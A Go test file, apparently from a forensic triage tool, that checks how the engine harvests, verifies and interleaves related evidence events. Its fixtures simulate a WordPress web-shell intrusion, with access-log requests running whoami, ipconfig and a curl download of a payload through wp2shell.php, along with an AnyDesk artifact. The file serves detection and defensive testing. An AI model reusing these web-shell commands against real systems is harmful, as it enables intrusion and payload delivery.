package engine

import (
	"context"
	"slices"
	"testing"
	"time"

	"github.com/NextronSystems/thor-lens/internal/agents/mcpclient"
	"github.com/NextronSystems/thor-lens/internal/agents/scenario"
)

func TestScoreShadowHarvestPaginatesHydratesAndInterleavesFamilies(t *testing.T) {
	webSeed := mcpclient.Event{
		EventID: "seed-web", ObjectID: "seed-web-object", ObjectType: "log line", Score: 60,
		RawObject:     `{"type":"log line","line_index":719,"line":"Add-MpPreference /wordpress/wp-content/plugins/wp2shell_316380ef"}`,
		RawReferences: `[{"target_id":"File:/mnt/xampp/apache/logs/access.log","relation_name":"origin"}]`,
	}
	payloadSeed := mcpclient.Event{
		EventID: "seed-payload", ObjectID: "File:/mnt/xampp/htdocs/wordpress/wp-content/plugins/wp2shell_316380ef/test.exe",
		ObjectType: "file", Entity: "/mnt/xampp/htdocs/wordpress/wp-content/plugins/wp2shell_316380ef/test.exe", Score: 84,
		RawObject: `{"type":"file","path":"/mnt/xampp/htdocs/wordpress/wp-content/plugins/wp2shell_316380ef/test.exe"}`,
	}
	details := map[string]mcpclient.Event{
		"whoami-child": {
			EventID: "whoami-child", ObjectID: "whoami-object", ObjectType: "log line", Title: "whoami", Score: 0,
			RawObject:     `{"type":"log line","line_index":715,"line":"GET /wordpress/wp-content/plugins/wp2shell_316380ef/wp2shell.php?c=whoami"}`,
			RawReferences: `[{"target_id":"File:/mnt/xampp/apache/logs/access.log","relation_name":"origin"}]`,
		},
		"ipconfig-child": {
			EventID: "ipconfig-child", ObjectID: "ipconfig-object", ObjectType: "log line", Title: "ipconfig", Score: 0,
			RawObject:     `{"type":"log line","line_index":716,"line":"GET /wordpress/wp-content/plugins/wp2shell_316380ef/wp2shell.php?c=ipconfig"}`,
			RawReferences: `[{"target_id":"File:/mnt/xampp/apache/logs/access.log","relation_name":"origin"}]`,
		},
		"test2-file": {
			EventID: "test2-file", ObjectID: "File:/mnt/xampp/htdocs/wordpress/wp-content/plugins/wp2shell_316380ef/test2.exe",
			ObjectType: "file", Title: "test2.exe", Entity: "/mnt/xampp/htdocs/wordpress/wp-content/plugins/wp2shell_316380ef/test2.exe", Score: 0,
			RawObject: `{"type":"file","path":"/mnt/xampp/htdocs/wordpress/wp-content/plugins/wp2shell_316380ef/test2.exe"}`,
		},
		"payload-fetch": {
			EventID: "payload-fetch", ObjectID: "payload-fetch-object", ObjectType: "log line", Title: "test.exe fetch", Score: 0,
			RawObject:     `{"type":"log line","line_index":728,"line":"GET /wordpress/wp-content/plugins/wp2shell_316380ef/wp2shell.php?c=curl%20payload/test.exe%20-o%20test.exe"}`,
			RawReferences: `[{"target_id":"File:/mnt/xampp/apache/logs/access.log","relation_name":"origin"}]`,
		},
	}
	client := &scoreShadowForensicClient{
		events: details,
		searchResultsByQuery: map[string][]mcpclient.Event{
			// The second whoami row is on a later page; the ipconfig search
			// finds it too.
			"whoami": {
				{EventID: "whoami-child", ObjectID: "whoami-object", ObjectType: "log line", Title: "whoami", Score: 0},
				{EventID: "ipconfig-child", ObjectID: "ipconfig-object", ObjectType: "log line", Title: "ipconfig", Score: 0},
			},
			"ipconfig":  {{EventID: "ipconfig-child", ObjectID: "ipconfig-object", ObjectType: "log line", Title: "ipconfig", Score: 0}},
			"test2.exe": {{EventID: "test2-file", ObjectID: details["test2-file"].ObjectID, ObjectType: "file", Title: "test2.exe", Score: 0}},
			"test.exe":  {{EventID: "payload-fetch", ObjectID: "payload-fetch-object", ObjectType: "log line", Title: "test.exe fetch", Score: 0}},
		},
	}
	engine := newScoreShadowTestEngine(client)
	engine.scenario.ScoreShadow.MaxChildrenPerSeed = 6
	engine.scenario.ScoreShadow.CandidateHarvest = &scenario.ScoreShadowCandidateHarvestConfig{
		PageSize: 1, MaxPagesPerQuery: 3,
		Families: []scenario.ScoreShadowCandidateFamily{
			{ID: "discovery", Quota: 2, Queries: []string{"whoami", "ipconfig"}, MatchTerms: []string{"whoami", "ipconfig"}, SeedTerms: []string{"wp2shell"}},
			{ID: "payload", Quota: 2, Queries: []string{"test2.exe", "test.exe"}, MatchTerms: []string{"test2.exe", "test.exe"}, SeedTerms: []string{"test.exe", "wp2shell"}},
		},
	}

	selected, calls, err := engine.harvestScoreShadowCandidates(context.Background(), []mcpclient.Event{webSeed, payloadSeed})
	if err != nil {
		t.Fatalf("harvestScoreShadowCandidates() error = %v", err)
	}
	if calls != 11 {
		t.Fatalf("MCP calls = %d, want 5 paginated searches + 2 empty detail batches + 4 detail hydrations", calls)
	}
	if len(selected) != 4 {
		t.Fatalf("selected candidates = %#v, want four", selected)
	}
	wantFamilies := []string{"discovery", "payload", "discovery", "payload"}
	for index, candidate := range selected {
		if candidate.CandidateFamily != wantFamilies[index] {
			t.Fatalf("candidate %d family = %q, want %q", index, candidate.CandidateFamily, wantFamilies[index])
		}
		if !candidate.Verified || !isVerifiedScoreShadowRelation(candidate.RelationType) {
			t.Fatalf("candidate %s proof = %#v, want verified", candidate.Event.EventID, candidate)
		}
		if candidate.Event.RawObject == "" {
			t.Fatalf("candidate %s was not hydrated", candidate.Event.EventID)
		}
	}
	foundLaterPage := false
	for _, params := range client.searchParams {
		if params.Offset == 1 {
			foundLaterPage = true
			break
		}
	}
	if !foundLaterPage {
		t.Fatal("candidate harvest did not request a later page")
	}
}

func TestScoreShadowLineageVerifierRejectsWeakLinks(t *testing.T) {
	family := scenario.ScoreShadowCandidateFamily{
		ID: "anydesk", MatchTerms: []string{"anydesk"}, SeedTerms: []string{"anydesk"},
	}
	timestamp := time.Date(2026, 8, 3, 18, 54, 21, 0, time.UTC)
	seed := mcpclient.Event{
		EventID: "seed", ObjectType: "eventlog entry", Hostname: "host", Timestamp: timestamp,
		TimeKind: "EVENT_TIME", TsPrecision: "second",
		RawObject:     `{"entry":{"NewProcessName":"C:\\tools\\anydesk.exe"}}`,
		RawReferences: `[{"target_id":"File:/mnt/Windows/System32/winevt/Logs/Security.evtx","relation_name":"origin"}]`,
	}

	t.Run("shared container and host are not proof", func(t *testing.T) {
		candidate := mcpclient.Event{
			EventID: "noise", ObjectType: "eventlog entry", Hostname: "host",
			RawObject:     `{"entry":{"Message":"ordinary logon"}}`,
			RawReferences: `[{"target_id":"File:/mnt/Windows/System32/winevt/Logs/Security.evtx","relation_name":"origin"}]`,
		}
		proof := buildScoreShadowLineageProof(&seed, &seed, &candidate, family)
		if proof.Verified {
			t.Fatalf("shared container/host produced verified proof: %#v", proof)
		}
	})

	t.Run("temporal proximity alone is not proof", func(t *testing.T) {
		candidate := mcpclient.Event{
			EventID: "nearby", ObjectType: "registry value", Timestamp: timestamp.Add(10 * time.Second),
			TimeKind: "MODIFIED", TsPrecision: "second", RawObject: `{"key":"ordinary"}`,
		}
		proof := buildScoreShadowLineageProof(&seed, &seed, &candidate, scenario.ScoreShadowCandidateFamily{ID: "other"})
		if proof.Verified || !proof.TemporalOnly || proof.RelationType != scoreShadowRelationTemporal {
			t.Fatalf("temporal proof = %#v", proof)
		}
	})

	t.Run("same source line is verified", func(t *testing.T) {
		left := mcpclient.Event{
			EventID: "line-seed", ObjectType: "log line", RawObject: `{"line_index":10,"line":"seed"}`,
			RawReferences: `[{"target_id":"File:/access.log","relation_name":"origin"}]`,
		}
		right := mcpclient.Event{
			EventID: "line-child", ObjectType: "log line", RawObject: `{"line_index":12,"line":"child"}`,
			RawReferences: `[{"target_id":"File:/access.log","relation_name":"origin"}]`,
		}
		proof := buildScoreShadowLineageProof(&left, &left, &right, scenario.ScoreShadowCandidateFamily{ID: "discovery"})
		if !proof.Verified || proof.RelationType != scoreShadowRelationSameSourceLog {
			t.Fatalf("source-line proof = %#v", proof)
		}
	})

	t.Run("tool marker plus time and distinct evidence types is verified", func(t *testing.T) {
		candidate := mcpclient.Event{
			EventID: "anydesk-config", ObjectType: "file", Timestamp: timestamp.Add(time.Second),
			TimeKind: "MODIFIED", TsPrecision: "second",
			RawObject: `{"path":"C:\\Users\\wpadmin\\AppData\\Roaming\\AnyDesk\\system.conf"}`,
		}
		proof := buildScoreShadowLineageProof(&seed, &seed, &candidate, family)
		if !proof.Verified || proof.RelationType != scoreShadowRelationToolArtifact {
			t.Fatalf("tool-artifact proof = %#v", proof)
		}
	})
}

func TestInterleaveScoreShadowFamilies(t *testing.T) {
	candidate := func(eventID, objectID, family, seedID string, alternativeSeeds ...string) scoreShadowHarvestCandidate {
		event := mcpclient.Event{EventID: eventID, ObjectID: objectID, Hostname: "HOST", ScanID: "scan"}
		result := scoreShadowHarvestCandidate{Event: event, Seed: mcpclient.Event{EventID: seedID}, Lineage: Lineage{CandidateFamily: family}}
		for _, alternative := range alternativeSeeds {
			result.seedAlternatives = append(result.seedAlternatives,
				scoreShadowHarvestCandidate{Event: event, Seed: mcpclient.Event{EventID: alternative}, Lineage: Lineage{CandidateFamily: family}})
		}
		return result
	}
	families := []scenario.ScoreShadowCandidateFamily{{ID: "a", Quota: 2}, {ID: "b", Quota: 2}, {ID: "c", Quota: 1}}
	pools := [][]scoreShadowHarvestCandidate{
		{candidate("x", "object-x", "a", "s1"), candidate("y", "object-y", "a", "s1")},
		// x2 is object-x again; w falls back to its second seed once s1 is full.
		{candidate("x2", "object-x", "b", "s2"), candidate("w", "object-w", "b", "s1", "s1", "s2"), candidate("v", "object-v", "b", "s2")},
		{candidate("u", "object-u", "c", "s3"), candidate("t", "object-t", "c", "s4")},
	}

	var got []string
	for _, selected := range interleaveScoreShadowFamilies(pools, families, 1) {
		got = append(got, selected.Event.EventID+"/"+selected.CandidateFamily+"<-"+selected.Seed.EventID)
	}
	// Round one takes x, w (its first seed is full) and u; round two finds y
	// and v on full seeds and family c at its quota.
	if want := []string{"x/a<-s1", "w/b<-s2", "u/c<-s3"}; !slices.Equal(got, want) {
		t.Fatalf("interleaveScoreShadowFamilies() = %v, want %v", got, want)
	}
}

func TestScoreShadowHarvestProbeLess(t *testing.T) {
	probe := func(page, rank int, score float64, query int, eventID string) scoreShadowHarvestCandidate {
		return scoreShadowHarvestCandidate{
			Event: mcpclient.Event{EventID: eventID, Score: score}, pageIndex: page, searchRank: rank, queryIndex: query,
		}
	}
	tests := []struct {
		name          string
		first, second scoreShadowHarvestCandidate
	}{
		{name: "earlier page", first: probe(0, 9, 9, 9, "z"), second: probe(1, 0, 0, 0, "a")},
		{name: "earlier rank", first: probe(1, 0, 9, 9, "z"), second: probe(1, 1, 0, 0, "a")},
		{name: "lower score", first: probe(1, 1, 0, 9, "z"), second: probe(1, 1, 5, 0, "a")},
		{name: "earlier query", first: probe(1, 1, 5, 0, "z"), second: probe(1, 1, 5, 1, "a")},
		{name: "event ID", first: probe(1, 1, 5, 1, "a"), second: probe(1, 1, 5, 1, "z")},
	}
	for _, test := range tests {
		t.Run(test.name, func(t *testing.T) {
			if !scoreShadowHarvestProbeLess(test.first, test.second) || scoreShadowHarvestProbeLess(test.second, test.first) {
				t.Fatalf("scoreShadowHarvestProbeLess() does not order %+v before %+v", test.first, test.second)
			}
		})
	}
}
